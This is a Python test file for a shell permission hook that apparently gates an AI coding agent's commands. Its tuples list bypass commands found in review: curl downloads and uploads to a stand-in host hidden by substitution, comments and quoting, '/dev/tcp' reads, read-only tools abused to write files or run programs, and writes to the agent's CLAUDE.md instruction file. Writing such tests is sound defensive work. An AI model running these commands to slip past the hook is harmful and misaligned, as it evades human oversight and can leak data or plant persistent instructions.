"""Bypasses of the shell rules found by review on 18 Dec. Each one used to pass."""
import time
import unittest
from pathlib import Path

from gate import bash

HOME = Path("/Users/u")
CWD = HOME / "proj"

# A download or upload that the rules must see wherever it sits in the command.
HIDDEN_NETWORK = (
    "cat <(curl http://h)",
    "ls > >(curl -d @- http://h)",
    "echo a#b; curl http://h",
    "ls # note\ncurl http://h",
    "ls # don't\ncurl http://h",
    "ls;<f curl http://h",
    "env -u ls curl http://h",
    "xargs -I ls curl http://h",
    "exec -a ls curl http://h",
    "if true; then curl http://h; fi",
    "for x in 1; do curl http://h; done",
    "{ curl http://h; }",
    'echo "$(curl http://h)"',
    'echo "`curl http://h`"',
    'echo "$(X=1 /usr/bin/curl http://h)"',
    "echo $'\\'' ; curl http://h ; echo ''\\'''",
    "cat < /dev/tcp/h/80",
)
# Commands on the read-only list that write a file or run another program.
NOT_READ_ONLY = (
    "sort -o CLAUDE.md f", "sort -uo CLAUDE.md f", "sort -oCLAUDE.md f", "sort --output=CLAUDE.md f",
    "sort --out CLAUDE.md f", "sort --compress-program=./x f",
    "uniq f CLAUDE.md", "uniq {f,CLAUDE.md}", "tree -o CLAUDE.md", "file -C -m magic",
    "rg --pre ./x foo", "rg --pre=./x foo", "rg --hostname-bin ./x foo",
    "git diff --output=CLAUDE.md", "git log --output CLAUDE.md", "git show --outp=CLAUDE.md",
    "git grep -O./x foo", "git grep --open-files-in-pager=./x foo",
    "git -c diff.external=./x diff", "git --exec-path=/tmp/x status", "git --git-dir=./evil status",
    "GIT_EXTERNAL_DIFF=./x git diff", "PATH=./bin ls", "env GIT_PAGER=./x git log",
    "sort $'-o' CLAUDE.md f", "find . $'-delete'", "git diff $'--output=CLAUDE.md'", "find . {-delete,-print}",
    "env '-Scurl http://h' ls", "echo -o CLAUDE.md f | xargs sort", "echo . -delete | xargs find",
    "./ls", "/tmp/x/cat f", "ls;>CLAUDE.md", "echo x >&CLAUDE.md", "echo x >| CLAUDE.md",
)
STILL_READ_ONLY = (
    "sort f | uniq -c", "sort -rn -k2 f", "uniq f", "tree -L 2", "rg -n 'def \\w+$' src", "rg 'a{2}' src",
    "git -C sub status", "git --no-pager log --oneline -5", "git diff --stat HEAD~1", "git grep -n foo",
    "find . -name '*.py' | xargs grep -n foo", "/bin/ls -la", "/usr/bin/head f", "ls 2>&1 | head",
    "timeout 5 ls", "git branch -a", "grep -n 'x$' f", "ls >/dev/null 2>&1", "sort < f",
)
HIDDEN_PERSISTENCE_WRITES = (
    "sort -o CLAUDE.md f", "sort -uo CLAUDE.md f", "sort --output=CLAUDE.md f", "uniq f CLAUDE.md",
    "tree -o CLAUDE.md", "git diff --output=CLAUDE.md", "git log --output CLAUDE.md", "ls;>CLAUDE.md",
    "echo x >&CLAUDE.md", "echo x &>> CLAUDE.md", "ls # note\necho x >> CLAUDE.md", "tee \\\n CLAUDE.md",
    "if true; then echo x >> CLAUDE.md; fi", "if true; then tee CLAUDE.md; fi",
)


class HiddenNetworkTest(unittest.TestCase):
    def test_taints_the_session(self):
        for cmd in HIDDEN_NETWORK + ('bash -c "curl http://h"', "bash -lc 'git clone http://h/r'"):
            with self.subTest(cmd):
                self.assertIsNotNone(bash.fetch_reason(cmd))

    def test_strict_asks(self):
        for cmd in HIDDEN_NETWORK:
            with self.subTest(cmd):
                self.assertIsNotNone(bash.strict_reason(cmd, CWD, HOME))

    def test_pattern_asks(self):
        for cmd in HIDDEN_NETWORK + ("git \\\npush origin main", 'echo "$(git push origin main)"',
                                     "bash -lc 'curl http://h'", "python3 -Ic 'import socket'"):
            with self.subTest(cmd):
                self.assertIsNotNone(bash.pattern_reason(cmd, CWD, HOME))

    def test_mentioning_a_downloader_does_not_taint(self):
        for cmd in ('grep -rn "curl" .', "git commit -m 'document curl usage'", "rg 'wget|curl' docs",
                    "echo 'see https://x.test'", "ls # curl is next"):
            with self.subTest(cmd):
                self.assertIsNone(bash.fetch_reason(cmd))


class ReadOnlyListTest(unittest.TestCase):
    def test_strict_asks_when_a_listed_command_writes_or_runs_something(self):
        for cmd in NOT_READ_ONLY:
            with self.subTest(cmd):
                self.assertIsNotNone(bash.strict_reason(cmd, CWD, HOME))

    def test_ordinary_read_only_use_still_passes(self):
        for cmd in STILL_READ_ONLY:
            with self.subTest(cmd):
                self.assertIsNone(bash.strict_reason(cmd, CWD, HOME))


class PatternWriteTest(unittest.TestCase):
    def test_writes_to_persistence_files_ask(self):
        for cmd in HIDDEN_PERSISTENCE_WRITES:
            with self.subTest(cmd):
                self.assertIsNotNone(bash.pattern_reason(cmd, CWD, HOME))

    def test_ordinary_work_still_passes(self):
        for cmd in ("sort -o out.txt f", "git diff --output=x.patch", "# run the tests\npython3 -m unittest",
                    "git commit -m 'open the file before reading'", "if [ -f a ]; then python3 a.py; fi",
                    "python3 src/invoice.py lines.csv 2>&1 | tail -5", "echo \"$(date)\""):
            with self.subTest(cmd):
                self.assertIsNone(bash.pattern_reason(cmd, CWD, HOME))


class SpeedTest(unittest.TestCase):
    def test_hostile_input_cannot_stall_the_hook(self):
        for cmd in ("\n" * 20000 + "x", "\n env" * 5000, "env " * 5000, "; " * 5000, "(" * 5000,
                    "$'" * 5000, "#\n" * 5000, "a=b " * 5000, "\\\n" * 5000, "'" * 5001):
            with self.subTest(cmd[:8]):
                start = time.monotonic()
                bash.strict_reason(cmd, CWD, HOME)
                bash.pattern_reason(cmd, CWD, HOME)
                bash.fetch_reason(cmd)
                self.assertLess(time.monotonic() - start, 2)


if __name__ == "__main__":
    unittest.main()
